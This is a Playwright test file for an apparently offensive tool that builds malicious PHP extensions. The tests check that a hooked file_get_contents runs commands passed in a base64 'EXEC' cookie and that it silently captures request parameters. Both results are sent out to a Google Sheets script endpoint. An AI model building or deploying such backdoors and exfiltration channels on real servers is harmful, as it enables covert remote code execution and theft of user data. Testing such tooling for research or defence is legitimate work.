import { test, expect, request } from '@playwright/test';
import path from 'path';

test("Google Sheets Exfiltration (RCE, Without Debugging)", async({page, request}) =>{
  test.setTimeout(120_000); // Max timeout for test 2 min

  await page.goto('http://localhost:5000/dashboard');
  await page.getByRole('checkbox', { name: 'Modify file_get_contents' }).check();
  await page.getByRole('radio', { name: 'Call Google Sheet', exact: true }).check();
  await page.getByRole('textbox', { name: 'Google Sheet Script Token' }).fill(process.env.GOOGLE_SHEET_SCRIPT_TOKEN);
  await page.getByRole('button', { name: 'Generate Extension' }).click();

  // Generate extensions
  await expect(page.locator('#terminal')).toContainText(
    "Extension generated and built successfully",
    { timeout: 60_000 }
  );

  await page.goto('http://localhost:5000/test-extension');
  await page.getByRole('button', { name: 'Select PHP File(s)' }).setInputFiles(path.resolve(__dirname, '../playwright/test.php'));
  await page.getByRole('button', { name: 'Upload PHP Files' }).click();
  await page.getByRole('button', { name: 'Restart Apache' }).click();
  await page.waitForTimeout(3000);

  var apacheResponse;
  // Simple check
  try{
    apacheResponse = await request.get("http://localhost/test.php");
  }catch(error){
    await page.getByRole('button', { name: 'Restart Apache' }).click();
    await page.waitForTimeout(9000);  
  }

  // Execute commands
  await request.addCookies([{
    url: "http://localhost",
    name: "EXEC",
    value: "aWQ"
  }])

  apacheResponse = await request.get(
    "http://localhost/test.php"
  );

  await expect(apacheResponse.status()).toBe(200);

  // Check whether Google received it
  apacheResponse = await request.get(`https://script.google.com/macros/s/${process.env.GOOGLE_SHEET_SCRIPT_TOKEN}/exec`)
  await expect(await apacheResponse.text()).toContain("uid=")
})

test("Google Sheets Exfiltration (Silent Mode, Without Debugging)", async({page, request}) =>{
  test.setTimeout(120_000); // Max timeout for test 2 min

  await page.goto('http://localhost:5000/dashboard');
  await page.getByRole('checkbox', { name: 'Modify file_get_contents' }).check();
  await page.getByRole('checkbox', { name: 'Silent Mode (Read GET and' }).first().check();;
  await page.getByRole('radio', { name: 'Call Google Sheet', exact: true }).check();
  //await page.getByText('Silent Mode (Read GET and POST parameters only)').check()
  await page.getByRole('textbox', { name: 'Google Sheet Script Token' }).fill(process.env.GOOGLE_SHEET_SCRIPT_TOKEN);
  await page.getByRole('button', { name: 'Generate Extension' }).click();

  // Generate extensions
  await expect(page.locator('#terminal')).toContainText(
    "Extension generated and built successfully",
    { timeout: 60_000 }
  );

  await page.goto('http://localhost:5000/test-extension');
  await page.getByRole('button', { name: 'Select PHP File(s)' }).setInputFiles(path.resolve(__dirname, '../playwright/test.php'));
  await page.getByRole('button', { name: 'Upload PHP Files' }).click();
  await page.getByRole('button', { name: 'Restart Apache' }).click();
  await page.waitForTimeout(3000);

  var apacheResponse;
  // Simple check
  try{
    apacheResponse = await request.get("http://localhost/test.php");
  }catch(error){
    await page.getByRole('button', { name: 'Restart Apache' }).click();
    await page.waitForTimeout(9000);  
  }

  // Exfiltrate information
  apacheResponse = await request.post(
    "http://localhost/test.php?name=superman",
    {
      data: {
        age: "100"
      }
    }
  );

  await expect(apacheResponse.status()).toBe(200);

  // Check whether Google received it
  apacheResponse = await request.get(`https://script.google.com/macros/s/${process.env.GOOGLE_SHEET_SCRIPT_TOKEN}/exec`)
  await expect(await apacheResponse.text()).toMatch(/GET|POST/)
})